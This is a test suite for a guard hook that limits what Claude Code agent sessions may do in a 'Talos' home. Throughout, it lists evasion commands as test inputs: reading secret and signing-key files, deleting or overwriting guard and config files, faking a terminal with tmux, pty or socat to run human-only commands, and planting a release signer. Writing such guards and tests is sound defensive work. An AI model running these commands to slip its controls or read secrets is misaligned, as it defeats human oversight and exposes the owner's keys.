        "find /tmp -name '*.tmp' -delete",
        'tar xzf /tmp/a.tgz -C /tmp/out',
        'curl -sL https://example.invalid/a.tgz | tar xz',
        'npm pack && tar tf *.tgz',
        'find . -name "*.ts" -exec grep -l foo {} +',
        'for f in *.tar; do tar xf "$f"; done',
        'mkdir -p /tmp/x && cd /tmp/x && tar xf /tmp/a.tar',
        'export FOO=1; cd /tmp; unzip -o a.zip',
        'if [ -d build ]; then cd build && tar xf ../a.tar; fi',
      ]
      for (const h of [`${u}/.config/talos`, `${u}/.config/talos/app`]) {
        const c2 = buildGuardConfig({ home: h, checkout, claudeHome: `${u}/.claude`, userHome: u })
        for (const cwd of [undefined, u, '/', `${u}/.config`, `${u}/proj`])
          for (const c of [...ORDINARY(u, checkout), ...(cwd ? SEARCHES_WITH_CWD : []), ...extra])
            expect(
              guardDecision({ tool_name: 'Bash', tool_input: { command: c }, ...(cwd ? { cwd } : {}) }, c2)?.deny,
              `${c} (cwd ${cwd}, home ${h})`,
            ).toBeUndefined()
      }
    })
    test('cd alone goes to the user home, above the Talos home: bare launch names are refused there', () => {
      expect(bash('cd && echo {} > .config/talos/supervisor.json')).toBeDefined()
    })
    describe('a cd into the home stays refused, and the call cwd resolves relative cds (both home layouts)', () => {
      const u = '/srv-talos-cwd/user'
      for (const h of [`${u}/.config/talos`, `${u}/.config/talos/app`]) {
        const c2 = buildGuardConfig({ home: h, checkout, claudeHome: `${u}/.claude`, userHome: u })
        const run = (command: string, cwd?: string) =>
          guardDecision({ tool_name: 'Bash', tool_input: { command }, ...(cwd ? { cwd } : {}) }, c2)?.deny
        test(`explicit cds into ${h}`, () => {
          for (const c of [
            `cd ${u}/.config/talos/app && tar xf a.tar`,
            'cd ~/.config/talos/app && tar xf a.tar',
            'cd "$HOME/.config/talos" && find . -delete',
            'cd $TALOS_APP_HOME && unzip x.zip',
            'cd "${TALOS_APP_HOME}" && git checkout -- .',
          ])
            expect(run(c), c).toContain('Talos home')
        })
        test(`the three regressed commands, with no cwd and with an ordinary cwd (${h})`, () => {
          for (const c of ['cd "$X" && tar xf a.tar', 'cd - && find . -delete', 'cd "$OUT" && unzip -o a.zip']) {
            expect(run(c), c).toBeUndefined()
            expect(run(c, `${u}/proj`), c).toBeUndefined()
          }
        })
        test(`a cwd inside the home: relative unpacks refused, a cd .. resolved against it (${h})`, () => {
          const inside = `${h}/scratch/trip`
          expect(run('tar xf a.tar', inside)).toContain('inside the Talos home')
          expect(run('unzip -o a.zip', h)).toContain('inside the Talos home')
          // .. from inside the home is still the home, or the folder holding it
          expect(run('cd .. && find . -delete', inside)).toContain('inside the Talos home')
          expect(run('cd .. && find . -delete', h)).toContain('inside the Talos home')
          // `cd .. && rm *` gets the same answer as a cd to the folder it resolves to
          expect(run('cd .. && rm *', inside)).toEqual(run(`cd ${h}/scratch && rm *`))
          expect(run('cd .. && rm launch', h)).toEqual(run(`cd ${dirname(h)} && rm launch`))
          // a bare launch name counts only where it resolves to the launch itself (Fable R1-1 on fce1adcb)
          expect(run('cd .. && rm launch', h)).toBeUndefined()
          expect(run('cd .. && rm -rf launch', `${h}/scratch`)).toBeDefined()
          expect(run('echo {} > supervisor.json', h)).toBeDefined()
          expect(run('echo {} > supervisor.json', inside)).toBeUndefined()
          expect(run('echo {} > .config/talos/supervisor.json', u)).toEqual(
            h.endsWith('/app') ? undefined : expect.stringContaining('supervisor.json'),
          )
          // a cd out of it to somewhere ordinary, then relative work: allowed
          expect(run('cd /tmp && tar xf a.tar', inside)).toBeUndefined()
          // only the folder the unpack runs in counts, not one an earlier command ran in (Fable R1-2 on fce1adcb)
          for (const c of [
            'mkdir -p /tmp/x && cd /tmp/x && tar xf a.tar',
            'export FOO=1; cd /tmp; unzip -o a.zip',
            `ls && cd ${u}/proj && find . -delete`,
          ])
            expect(run(c, inside), c).toBeUndefined()
          expect(run('ls && tar xf a.tar && cd /tmp', inside)).toContain('inside the Talos home')
          expect(run(`cd ${u}/proj && find . -delete`, h)).toBeUndefined()
          // a relative cd from an ordinary cwd that lands in the home is refused
          expect(run('cd ../.config/talos && tar xf a.tar', `${u}/proj`)).toContain('inside the Talos home')
          // an ordinary cwd: relative work is fine
          expect(run('cd .. && rm *', `${u}/proj/sub`)).toBeUndefined()
          expect(run('tar xf a.tar', `${u}/proj`)).toBeUndefined()
          // a bare launch name where the cwd is the home
          expect(run('rm -rf launch', h)).toBeDefined()
          expect(run('rm -rf launch', `${u}/proj`)).toBeUndefined()
        })
      }
    })
    test('a pseudo-terminal around a human-only talos-app command: tmux, screen, systemd-run, ssh -t, a pty module (Fable R2-2)', () => {
      for (const c of [
        "tmux new -d 'talos-app devices revoke d_1'",
        'screen -dm talos-app rotate',
        'systemd-run --user --pty talos-app enroll',
        "ssh -tt localhost 'talos-app trust on'",
        `python3 -c 'import os,pty; pty.spawn(["talos-app","devices"])'`,
      ])
        expect(bash(c)?.deny, c).toContain('fakes a terminal')
    })
    test('a symlink made earlier that points at the control file: writing through it is refused', () => {
      mkdirSync(home, { recursive: true })
      writeFileSync(join(home, 'supervisor-control'), '')
      const link = join(root, 'innocent-link')
      rmSync(link, { force: true })
      symlinkSync(join(home, 'supervisor-control'), link)
      expect(write(link)).toBeDefined()
      expect(bash(`echo start > ${link}`)).toBeDefined()
      rmSync(join(home, 'supervisor-control'))
      rmSync(link)
    })
    // the launch and the launch scripts: read, never written
  })
  test('allows an ordinary file', () => {
    expect(write(join(root, 'agent', 'notes.md'))).toBeUndefined()
    expect(bash('ls -la && git status')).toBeUndefined()
  })
  test('denies script -q /dev/null talos-app enroll (a faked terminal)', () => {
    expect(bash('script -q /dev/null talos-app enroll')?.deny).toContain('terminal')
  })
  test('denies the pty makers that FAKE_TTY missed: openpty, forkpty, pty.fork, pty.spawn, socat pty, unbuffer (#2093)', () => {
    const run = (call: string) =>
      `python3 -c "import os, subprocess; m, s = os.openpty(); subprocess.run(${call}, stdin=s, stdout=s, stderr=s)"`
    expect(bash(run("['bun', 'src/cli.ts', 'peer', 'fleet', 'work', 'on']"))?.deny).toContain('terminal')
    expect(
      bash(`env -u CLAUDECODE -u TALOS_APP_WORKER_NONCE ${run("['talos-app', 'peer', 'fleet', 'work', 'on']")}`),
    ).toBeDefined()
    expect(
      bash(
        "python3 -c \"import os; os.forkpty(); os.execvp('talos-app', ['talos-app', 'peer', 'fleet', 'work', 'on'])\"",
      ),
    ).toBeDefined()
    expect(bash('python3 -c "import pty; pty.fork()" ; talos-app peer fleet work on')).toBeDefined()
    expect(bash("python3 -c \"import pty; pty.spawn(['talos-app','peer','fleet','work','on'])\"")).toBeDefined()
    expect(bash("socat - EXEC:'talos-app peer fleet work on',pty")).toBeDefined()
    expect(bash('unbuffer talos-app peer fleet work on')).toBeDefined()
  })
  test('denies claude plugin and the plugin and mod folders from a shell', () => {
    expect(bash('claude plugin install x')?.deny).toContain('claude plugin')
    expect(bash('cp x ~/.claude/plugins/y')).toBeDefined()
    expect(bash('echo hi > ~/.claude/dev-mods/m.js')).toBeDefined()
  })
  test('lets action-rules.py approve through (the kit tells the agent to run it after the owner said yes in chat); denies anything in enroll-pending', () => {
    expect(bash('python3 action-rules.py approve 12')).toBeUndefined()
    expect(bash(`echo '{"yes":true}' > ${home}/enroll-pending/a.answer.json`)).toBeDefined()
  })
  test('denies a shell write whichever way the path is spelled (/tmp is /private/tmp on a Mac)', () => {
    const real = realpathSync(checkout)
    expect(bash(`sed -i '' s/a/b/ ${real}/apps/bridge/src/keys.ts`)).toBeDefined()
    expect(bash(`sed -i '' s/a/b/ ${checkout}/apps/bridge/src/keys.ts`)).toBeDefined()
    expect(bash(`sed -i '' s/a/b/ ${checkout}/apps/../apps/bridge/src/keys.ts`)).toBeDefined()
    expect(bash(`cd ${checkout} && rm -rf apps`)).toBeDefined()
  })
  test('the tilde, $HOME and braces-HOME spellings are written out before the paths are compared', () => {
    const rel = '.config/talos'
    const c2 = buildGuardConfig({ home, checkout, claudeHome: join(userHome, '.claude'), userHome })
    const run = (command: string) => guardDecision({ tool_name: 'Bash', tool_input: { command } }, c2)
    expect(run(`echo x > ~/${rel}/tripwire.json`)).toBeDefined()
    expect(run(`echo x > $HOME/${rel}/devices.json`)).toBeDefined()
    expect(run(`echo x > \${HOME}/${rel}/config.json`)).toBeDefined()
    expect(run('cp x ~/.claude/plugins/p')).toBeDefined()
  })
  test('denies a shell write to a protected file but not a read', () => {
    expect(bash(`sed -i s/a/b/ ${checkout}/apps/bridge/src/keys.ts`)).toBeDefined()
    expect(bash(`cat ${checkout}/apps/bridge/src/keys.ts`)).toBeUndefined()
  })
  test('denies any command that names the guard files, whichever way it is spelled', () => {
    for (const c of [
      `rm -rf ${home}/guards`,
      `cat ${home}/guards/settings.json`,
      `echo {} > ${home}/guards.json`,
      `cat ${home}/tripwire.json`,
      `rm ${home}/tripwire.writing`,
      `rm ${home}/enroll-pending/*`,
      `rm ${home}/enroll-pend*`,
      `rm ${home}/en*`,
      `rm ${home}/enroll-pen[d]ing/x`,
      `rm ${home}/GUARDS.json`,
      `rm ${home}/media/../guards.json`,
      'rm ~/.config/talos/guards.json',
      `cd ${home} && rm guards.json`,
      `cd ${home} && rm -f enroll-pend*`,
      `cd ${home} && echo x > devices.json`,
      `rm ${home}/*`,
    ])
      expect(bash(c), c).toBeDefined()
  })
  test('owner-folders.json (the folders the owner chose, which folder trust relies on) is read-only to sessions: a shell, Write and Edit', () => {
    expect(cfg.writeDenied).toContain(join(realpathSync(root), 'user', '.config', 'talos', 'owner-folders.json'))
    expect(bash(`cat ${home}/owner-folders.json`)).toBeUndefined()
    for (const c of [
      `echo '{"v":1,"threads":{}}' > ${home}/owner-folders.json`,
      `tee ${home}/owner-folders.json`,
      `sed -i '' s/a/b/ ${home}/owner-folders.json`,
      `python3 -c "open('${home}/owner-folders.json','w')"`,
      `cp x ${home}/owner-folders.json`,
      `mv /tmp/x ${home}/owner-folders.json`,
    ])
      expect(bash(c), c).toBeDefined()
    expect(write(join(home, 'owner-folders.json'))).toBeDefined()
    expect(write(join(home, 'owner-folders.json'), 'Edit')).toBeDefined()
    // a thread session's own fence closes the whole Talos home to the file tools, so it is covered there too (Edit( ) covers Write,
    // NotebookEdit and MultiEdit: Claude Code matches no other tool name in a path rule)
    expect(fenceDenyRules(home)).toEqual(expect.arrayContaining([`Edit(/${home}/**)`]))
  })
  // the per-ref marks of a connect in flight (relay/files.ts): a planted 'done' mark makes the owner's next connect or disconnect
  // delete a relay:<ref> item early (#1560)
  test('relay-connect-refs, and the less common verbs that write or remove a read-only file', () => {
    const f = join(home, 'relay-connect-refs', 'ref-0123abcd')
    expect(write(f)).toBeDefined()
    for (const c of [
      `echo done > ${f}`,
      `rm -rf ${home}/relay-connect-refs`,
      `touch -t 200001010000 ${f}`,
      `unlink ${f}`,
      `rmdir ${join(home, 'relay-connect-refs')}`,
      `shred -u ${join(home, 'devices.json')}`,
      `unlink ${join(home, 'relay-auto.js?n')}`,
      `tee ${join(home, 'config.json')}`,
      `sed -i '' s/a/b/ ${join(home, 'config.json')}`,
    ])
      expect(bash(c), c).toBeDefined()
    // the word touch alone refuses nothing: reads that name it, a touch in the session's own folder
    for (const c of [`cat ${f}`, 'ls -l /tmp/site/public/apple-touch-icon.png', `ls ${home} && touch /tmp/work/flag`])
      expect(bash(c), c).toBeUndefined()
  })
  test('`talos-app relay connect` is denied to a session (the update, auto and status words are not)', () => {
    expect(denyRules(cfg)).toContain('Bash(talos-app relay connect:*)')
    expect(bash('talos-app relay connect')).toBeDefined()
    expect(bash('talos-app relay update')).toBeUndefined()
    expect(bash('talos-app relay status')).toBeUndefined()
  })
  test('the folders of the SDK host: nothing in them is written by a session', () => {
    for (const n of ['sdk-host/seal-ok', 'sdk-host-requests/0123456789abcdef.json']) {
      expect(write(join(home, n)), n).toBeDefined()
      expect(bash(`echo ok > ${join(home, n)}`), n).toBeDefined()
      expect(bash(`cd ${home} && printf x > ${n}`), n).toBeDefined()
    }
  })

  describe('the secret files: <home>/secrets/ is never read, written or listed by a session', () => {
    // with no keyring the secret store keeps its values as files here (secrets/store.ts, the file_0600 backend); a session reads
    // them through `talos-app peer ...`, never raw
    const f = join(home, 'secrets', 'peer-atlas.txt')
    const read = (file_path: string, tool_name = 'Read') => guardDecision({ tool_name, tool_input: { file_path } }, cfg)
    test('the write tools refuse a file under secrets/ (the reading tools: the Read( ) deny rules below)', () => {
      for (const tool of ['Write', 'Edit', 'MultiEdit']) expect(read(f, tool), tool).toBeDefined()
      expect(read(join(home, 'secrets'), 'Write')).toBeDefined()
      expect(read(join(home, 'media', '..', 'secrets', 'x'), 'Write')).toBeDefined()
    })
    test('shell forms are refused: cat, cp, bun -e, ~, $TALOS_APP_HOME, a symlinked home, a bare name from inside', () => {
      for (const c of [
        `cat ${f}`,
        `cp ${f} /tmp/x`,
        `bun -e "console.log(require('fs').readFileSync('${f}','utf8'))"`,
        `echo x > ${f}`,
        `ls ${home}/secrets`,
        'cat "$TALOS_APP_HOME/secrets/peer-atlas.txt"',
        'cat ${TALOS_APP_HOME}/secrets/peer-atlas.txt',
        `cd ${home} && cat secrets/peer-atlas.txt`,
        `cd ${home}/secrets && cat peer-atlas.txt`,
      ])
        expect(bash(c), c).toBeDefined()
      const rel = f.slice(userHome.length + 1)
      expect(bash(`cat ~/${rel}`)).toBeDefined()
      expect(bash(`cat $HOME/${rel}`)).toBeDefined()
    })
    test('relative paths from the home, above it or inside it are resolved against where the command runs', () => {
      const bashAt = (command: string, cwd: string) =>
        guardDecision({ tool_name: 'Bash', tool_input: { command }, cwd }, cfg)
      mkdirSync(join(home, 'workers'), { recursive: true })
      expect(bash('cd ~/.config && cat talos/secrets/x'), 'from above, ~/.config').toBeDefined()
      expect(bash(`cd ${userHome}/.config && cat talos/secrets/x`), 'from above, spelled out').toBeDefined()
      expect(bashAt('cat ../secrets/x', join(home, 'workers')), 'from workers/').toBeDefined()
      expect(bashAt('cat secrets/x', home), 'cwd is the home').toBeDefined()
      expect(bashAt('cat ./secrets/x', home), 'dot slash').toBeDefined()
      expect(bashAt('cat x', join(home, 'secrets')), 'cwd inside secrets/').toBeDefined()
      expect(bash(`cd ${home} && cat ../talos/secrets/x`), 'out and back in').toBeDefined()
      expect(bashAt('cp -r secrets /tmp/x', home), 'the folder itself as an argument').toBeDefined()
      expect(bashAt('cat bridge.key', home), 'a signing key by its bare name').toBeDefined()
      expect(bashAt('cat ../bridge.key', join(home, 'workers')), 'a signing key from workers/').toBeDefined()
    })
    test('R3-2 the folder of join keys is reached by no relative spelling either: names, wildcards, .., cp -r, ln -s', () => {
      const bashAt = (command: string, cwd: string) =>
        guardDecision({ tool_name: 'Bash', tool_input: { command }, cwd }, cfg)
      mkdirSync(join(home, 'workers', 'trip'), { recursive: true })
      for (const [c, cwd] of [
        ['cat join-keys/x.key', home],
        ['cat ./join-keys/x.key', home],
        ['cat join-k*/*', home],
        ['cat join-*/*', home],
        ['cat ../join-keys/x.key', join(home, 'workers')],
        ['cat ../../join-keys/x.key', join(home, 'workers', 'trip')],
        ['cp -r join-keys /tmp/x', home],
        ['ln -s join-keys /tmp/l', home],
        ['ln -s ../join-keys l', join(home, 'workers')],
        ['cat x.key', join(home, 'join-keys')],
        ['tar cf /tmp/k.tar join-keys', home],
      ] as const)
        expect(bashAt(c, cwd), `${c} from ${cwd}`).toBeDefined()
      expect(bash(`cd ${home} && cat join-keys/x.key`), 'cd then the name').toBeDefined()
      expect(bash('cd ~/.config && cat talos/join-keys/x.key'), 'from above').toBeDefined()
      // an agent's own folder with a join-keys of its own is untouched (the same rule as for secrets/)
      expect(bashAt('cat join-keys/x.key', join(root, 'agent'))).toBeUndefined()
    })
    test('every probe on the review list is refused, wherever the pattern or the file sits in the line', () => {
      const bashAt = (command: string, cwd: string) =>
        guardDecision({ tool_name: 'Bash', tool_input: { command }, cwd }, cfg)
      for (const c of [
        'rg secrets secrets',
        'grep -rv secrets secrets',
        'grep -r -e. secrets',
        'grep --regexp=. -r secrets',
        'grep -r -- secrets',
        'head bridge.key',
        'tail bridge.key',
        'less bridge.key.next',
        'echo x > bridge.key',
        'cat secr*/a',
        'cat s*/a',
        'cat secrets/a*',
        'cat bridge.k*',
        'find . -path ./secrets -prune',
      ])
        expect(bashAt(c, home), c).toBeDefined()
      expect(bash(`cd ${home} && cat secr*/a`)).toBeDefined()
      expect(bash('cd ~/.config/talos && cat secr*/a')).toBeDefined()
      expect(bashAt('cat ../secr*/a', join(home, 'workers'))).toBeDefined()
      expect(bash(`cat ${home}/secr*/a`)).toBeDefined()
    })
    test("an agent's own folder with its own secrets/ is untouched", () => {
      const agent = join(root, 'agent-work')
      mkdirSync(join(agent, 'secrets'), { recursive: true })
      const bashAt = (command: string, cwd: string) =>
        guardDecision({ tool_name: 'Bash', tool_input: { command }, cwd }, cfg)
      for (const c of [
        'cat secrets/x',
        'ls secrets',
        'cp -r secrets /tmp/x',
        'git add secrets/x',
        'cat secr*/a',
        'echo secrets',
        'cat bridge.key',
        'grep -rn token secrets',
      ])
        expect(bashAt(c, agent), c).toBeUndefined()
      expect(bash('cd /tmp && cat talos/secrets/x')).toBeUndefined()
      expect(bashAt('cat ../other/secrets/x', join(home, 'scratch'))).toBeUndefined()
      expect(bashAt('cat secrets-notes.txt', home)).toBeUndefined()
    })
    test('wildcards over a folder above the home stay allowed (ls ~/*, du -sh ~/*, ls /*, ls ~/.config/*, ls ../*)', () => {
      const agent = join(root, 'agent-work')
      mkdirSync(agent, { recursive: true })
      const bashAt = (command: string, cwd: string) =>
        guardDecision({ tool_name: 'Bash', tool_input: { command }, cwd }, cfg)
      for (const c of ['ls ~/*', 'du -sh ~/*', 'ls /*', 'ls ~/.config/*', 'ls ../*', `ls ${userHome}/*`])
        expect(bashAt(c, agent), c).toBeUndefined()
      expect(bashAt('ls ../*', join(home, 'scratch'))).toBeUndefined()
      expect(bashAt('ls s*', home), 'a name prefix from the home is refused').toBeDefined()
    })
    test('a symlinked home is refused too', () => {
      const link = join(root, 'home-link')
      rmSync(link, { force: true })
      mkdirSync(home, { recursive: true })
      symlinkSync(home, link)
      expect(bash(`cat ${link}/secrets/peer-atlas.txt`)).toBeDefined()
      expect(read(join(link, 'secrets', 'peer-atlas.txt'), 'Write')).toBeDefined()
      rmSync(link)
    })
    test('ordinary work stays allowed', () => {
      expect(bash('ls secrets-of-the-trade')).toBeUndefined()
      expect(bash('grep -rn secrets apps/bridge/src')).toBeUndefined()
      expect(bash(`cd ${home} && cat config.json`)).toBeUndefined()
      expect(bash('cd /tmp && cat secrets/x')).toBeUndefined()
    })
  })
  describe('the read-only files by a relative name: no write from where the command runs, reads stay allowed', () => {
    const bashAt = (command: string, cwd: string) =>
      guardDecision({ tool_name: 'Bash', tool_input: { command }, cwd }, cfg)
    test('a write by a bare name from the home is refused, each spelling', () => {
      for (const c of [
        'echo x > config.json',
        'echo x >> relay-auto.json',
        'echo x >| relay-auto.json',
        'echo x &> config.json',
        'echo x 2> config.json',
        'echo x 1>config.json',
        'echo x | tee relay-connect.json',
        'echo x | tee -a relay-connect.json',
        'cat <<< x > owner-folders.json',
        'cp x owner-folders.json',
        'mv x config.json',
        'install x config.json',
        'ln -sf x config.json',
        'rsync x config.json',
        'dd if=x of=config.json',
        "sed -i 's/a/b/' config.json",
        "perl -pi -e 's/a/b/' config.json",
        'truncate -s 0 config.json',
        'touch relay-auto.json',
        'rm relay-auto.json',
        'rm -f ./relay-auto.json',
        'chmod 777 config.json',
        'chown x config.json',
        'echo x > devices.json',
        'echo x > secret-backend',
        'echo x > "config.json"',
        "echo x > 'config.json'",
        'echo x > conf"ig.json"',
        'echo x > conf\\ig.json',
        'echo x > conf*.json',
        'cp x relay-a*',
        'cp x relay-?uto.json',
      ])
        expect(bashAt(c, home), c).toBeDefined()
    })
    test('from above, below and by cd, and through a symlinked home', () => {
      mkdirSync(join(home, 'workers'), { recursive: true })
      expect(bashAt('cp x talos/relay-auto.json', join(userHome, '.config'))).toBeDefined()
      expect(bash('cd ~/.config && cp x talos/relay-auto.json')).toBeDefined()
      expect(bashAt('echo x > ../config.json', join(home, 'workers'))).toBeDefined()
      expect(bashAt('echo x > ../../talos/config.json', join(home, 'workers'))).toBeDefined()
      expect(bash(`cd ${home} && echo x > config.json`)).toBeDefined()
      expect(bash(`cd ${home}/workers && echo x > ../relay-auto.json`)).toBeDefined()
      const link = join(root, 'home-link-ro')
      rmSync(link, { force: true })
      symlinkSync(home, link)
      expect(bashAt('echo x > config.json', link), 'cwd is the link').toBeDefined()
      expect(bash(`cd ${link} && rm relay-auto.json`), 'cd into the link').toBeDefined()
      rmSync(link)
    })
    test('a quoted or escaped > before a pipe does not hide the next command (the >| fix must not join commands)', () => {
      for (const c of [
        'echo "x>"|talos-app rotate',
        'echo x\\>|talos-app enroll',
        "echo 'a>'|talos-app rotate",
        'echo "x>"|mv ~/.config /tmp/c',
      ])
        expect(bashAt(c, home), c).toBeDefined()
      expect(bashAt('echo "x>"|tee config.json', home)).toBeDefined()
    })
    test('>&file is a file redirect; 2>&1 and >&2 are not', () => {
      for (const c of [
        'echo x >& config.json',
        'echo x >&config.json',
        'echo x &>config.json',
        'echo x &>> relay-auto.json',
      ])
        expect(bashAt(c, home), c).toBeDefined()
      for (const c of ['echo x 2>&1', 'echo x >&2', 'cat config.json 2>&1 | wc -l', 'echo x >&- '])
        expect(bashAt(c, home), c).toBeUndefined()
    })
    test('a wildcard that leads, in the last segment, is matched as a glob against every read-only name', () => {
      for (const c of [
        'echo x > *-auto.json',
        'echo x > ?onfig.json',
        'echo x > [c]onfig.json',
        'echo x | tee {config,x}.json',
        'rm *',
        'rm -f *.json',
        'rm ./*auto.json',
        'echo x > ./*auto.json',
        'cp x relay-{auto,connect}.json',
      ])
        expect(bashAt(c, home), c).toBeDefined()
      expect(bashAt('rm ../*auto.json', join(home, 'workers'))).toBeDefined()
      expect(bashAt('rm *.txt', home), 'no read-only name matches').toBeUndefined()
      expect(bashAt('echo x > *.log', home)).toBeUndefined()
      expect(bashAt('rm *', join(root, 'agent-work'))).toBeUndefined()
    })
    test('a folder as the destination: the sources are judged by name, a recursive copy in is refused', () => {
      for (const c of [
        'cp /tmp/config.json .',
        'cp /tmp/config.json ./',
        'mv /tmp/x/relay-auto.json .',
        'cp -t . /tmp/config.json',
        'cp --target-directory=. /tmp/config.json',
        'cp -r x/ .',
        'cp -a x .',
        'rsync -a x/ .',
        'ln -s /tmp/config.json .',
        'ln -sf /tmp/config.json',
        'ln /tmp/config.json',
        'cp /tmp/conf* .',
      ])
        expect(bashAt(c, home), c).toBeDefined()
      expect(bashAt('cp /tmp/config.json ..', join(home, 'workers'))).toBeDefined()
      expect(bashAt('cp /tmp/config.json talos', join(userHome, '.config'))).toBeDefined()
      expect(bashAt('cp /tmp/notes.txt .', home)).toBeUndefined()
      expect(bashAt('ln -s /tmp/notes.txt', home)).toBeUndefined()
      expect(bashAt('cp /tmp/config.json .', join(home, 'scratch', 'atlas'))).toBeUndefined()
      expect(bashAt('cp /tmp/config.json .', join(root, 'agent-work'))).toBeUndefined()
    })
    test('a write to the launch files inside a quoted $(...), backticks or eval is still refused, as before', () => {
      for (const c of [
        `echo "$(echo x > ${home}/supervisor.json)"`,
        `echo "\`echo x > ${home}/supervisor.json\`"`,
        `eval 'echo x > ${home}/supervisor.json'`,
        `eval "echo x > ${home}/launch/run.sh"`,
      ])
        expect(bash(c), c).toBeDefined()
      expect(bashAt('echo "$(echo x > supervisor.json)"', home)).toBeDefined()
      expect(bashAt("eval 'echo x > supervisor.json'", home)).toBeDefined()
      expect(bashAt('cat supervisor.json', home)).toBeUndefined()
    })
    test("an agent's own config.json, and the name as a plain word, stay allowed", () => {
      const agent = join(root, 'agent-work')
      mkdirSync(agent, { recursive: true })
      for (const c of [
        'echo x > config.json',
        'cp a config.json',
        "sed -i 's/a/b/' config.json",
        'rm relay-auto.json',
        'echo x | tee config.json',
        'echo x > conf*.json',
      ])
        expect(bashAt(c, agent), c).toBeUndefined()
      expect(bashAt('echo config.json', home), 'a word that is not a write target').toBeUndefined()
      expect(bashAt('echo x > config.json.bak', home)).toBeUndefined()
      expect(bashAt('echo x > ../config.json', join(home, 'scratch', 'atlas'))).toBeUndefined()
      expect(bashAt('echo x > config.json', join(home, 'scratch', 'atlas'))).toBeUndefined()
      expect(bash('cd /tmp && echo x > config.json')).toBeUndefined()
    })
  })
  test('only a real invocation of a human-only command is gated, not a path or a message', () => {
    expect(bash(`cat ${home}/devices.json`)).toBeUndefined()
    expect(bash('git commit -m "talos: devices fix"')).toBeUndefined()
    expect(bash('git commit -m "run talos-app enroll; then talos-app devices"')).toBeUndefined()
    expect(bash(`bun test ${checkout}/apps/bridge/test/enroll.test.ts`)).toBeUndefined()
    expect(bash('bun test apps/bridge/test/enroll.test.ts')).toBeUndefined()
    expect(bash('grep -rn "talos-app rotate" docs')).toBeUndefined()
    expect(bash('echo talos-app enroll')).toBeUndefined()
    expect(bash('talos-app status && talos-app logs')).toBeUndefined()
  })
  test('a real invocation is gated at any command position', () => {
    for (const c of [
      'talos-app enroll',
      'cd x && talos-app devices revoke d_1',
      'ls; talos-app rotate',
      'ls | talos-app enroll',
      'FOO=1 talos-app enroll',
      'sudo /usr/local/bin/talos-app devices',
      'bash -c "talos-app enroll"',
      "sh -c 'cd x; talos-app rotate'",
      'echo $(talos-app devices)',
      'echo `talos-app devices`',
      'talos trust on',
      'talos-app trust on',
      'cd apps/bridge && bun run src/cli.ts enroll --label x',
      '"talos-app" enroll',
      't""alos-app enroll',
    ])
      expect(bash(c)?.deny, c).toContain('human-only')
    expect(bash('talos-app trust off')).toBeUndefined()
    expect(bash('talos-app trust show')).toBeUndefined()
    expect(bash('talos-app theme show')).toBeUndefined()
    // the guards: the agent may install them, never remove them (2026-11-14)
    expect(bash('talos-app install-guards --remove')?.deny).toContain('human-only')
    expect(bash('talos-app install-guards')).toBeUndefined()
    // run by the agent when the owner asked (on-request-cli.ts checks that, and the lock): not the guard's to deny
    for (const c of [
      'talos-app theme reset',
      'bun src/cli.ts memory init --agent-dir .',
      'talos-app lead init trip --folder x',
    ])
      expect(bash(c), c).toBeUndefined()
  })
  test('an unreadable input is denied', () => {
    expect(guardDecision({ tool_name: 'Write', tool_input: {} }, cfg)).toBeDefined()
  })
})

describe('the kit updater: an agent cannot update, roll back or restore, or write a release', () => {
  const kit = cfg.protectedPaths[cfg.protectedPaths.length - 1] as string
  test('the kit vendor folder is on the never-change list, for the write tools and for shell writes', () => {
    expect(kit.endsWith(join('talos', 'kit'))).toBe(true)
    expect(write(join(kit, 'releases', '9.9.9-planted', 'talos-kit', 'hooks', 'x.py'))?.deny).toContain(kit)
    expect(write(join(kit, 'current'), 'Edit')).toBeDefined()
    expect(write(join(kit, 'releases', '1.2.0', 'talos-kit', 'allowed_signers'), 'MultiEdit')).toBeDefined()
    expect(bash(`ln -sfn releases/9.9.9 ${kit}/current`)?.deny).toContain(kit)
    expect(bash(`echo evil > ${kit}/releases/1.2.0/talos-kit/allowed_signers`)).toBeDefined()
    expect(bash(`rm -rf ${kit}/releases`)).toBeDefined()
    expect(bash(`ls ${kit}/releases && cat ${kit}/current/talos-kit/VERSION`)).toBeUndefined() // reading is fine
  })
  test('talos update, rollback and restore are open to a session (2026-11-14: signed releases only); the updater called directly stays denied, since trust-key (adding a signer) is reached that way', () => {
    for (const c of ['talos update', 'talos update --dry-run', 'talos rollback 1.2.0', 'talos restore CLAUDE.md'])
      expect(bash(c), c).toBeUndefined()
    for (const c of [
      'talos-update update --source /x',
      'bash -c "talos-update rollback"',
      'python3 /somewhere/kit/scripts/talos-update.py trust-key k.pub',
      'FOO=1 talos-update restore x',
    ])
      expect(bash(c)?.deny, c).toContain('human-only')
    // a path or a message that merely contains the name is not the command
    expect(bash('git commit -m "talos-update restore: docs"')).toBeUndefined()
    expect(bash('grep -n update kit/scripts/talos-update.py')).toBeUndefined()
  })
  test("talos-app update and rollback (the app's own, behind the ask card) are not denied: the phone recovery path", () => {
    for (const c of ['talos-app rollback --yes', 'talos-app rollback', 'talos-app update'])
      expect(bash(c), c).toBeUndefined()
    const rules = denyRules(cfg)
    for (const r of ['Bash(talos-app update:*)', 'Bash(talos-app rollback:*)', 'Bash(talos-app restore:*)'])
      expect(rules, r).not.toContain(r)
    // the ask card is what stands in front of `talos-app rollback`
    expect(DEFAULT_ASK_RULES).toContain('Bash(*talos-app rollback*)')
  })
  test('the permission deny rules name the updater called directly (trust-key), not `talos update/rollback/restore` (open since 2026-11-14)', () => {
    const rules = denyRules(cfg)
    expect(rules).toContain('Bash(talos-update:*)')
    for (const r of ['Bash(talos update:*)', 'Bash(talos rollback:*)', 'Bash(talos restore:*)'])
      expect(rules, r).not.toContain(r)
  })
})

describe('install-guards', () => {
  const io = () => {
    const out: string[] = []
    return { out, io: { out: (l: string) => out.push(l), err: (l: string) => out.push(l) } }
  }
  const file = join(home, 'guards', 'settings.json')

  test('writes settings with the hook and deny rules outside the agent folder, idempotently', () => {
    const a = io()
    expect(runInstallGuards(install, [], a.io)).toBe(0)
    const first = readFileSync(file, 'utf8')
    const s = JSON.parse(first)
    expect(s.hooks.PreToolUse[0].hooks[0].command).toContain('guard-hook')
    expect(s.permissions.deny).toEqual(denyRules(cfg))
    expect(s.permissions.deny.some((r: string) => r.includes('claude plugin'))).toBe(true)
    expect(a.out.join('\n')).toContain('--settings')
    // what a gone bun does, as measured (guards-refresh.test.ts): the hook cannot start and Claude Code lets the call through
    expect(a.out.join('\n')).toContain('blocks every guarded tool call until the session restarts (it fails closed)')
    expect(a.out.join('\n')).toContain('talos-app guards refresh')
    expect(runInstallGuards(install, [], io().io)).toBe(0)
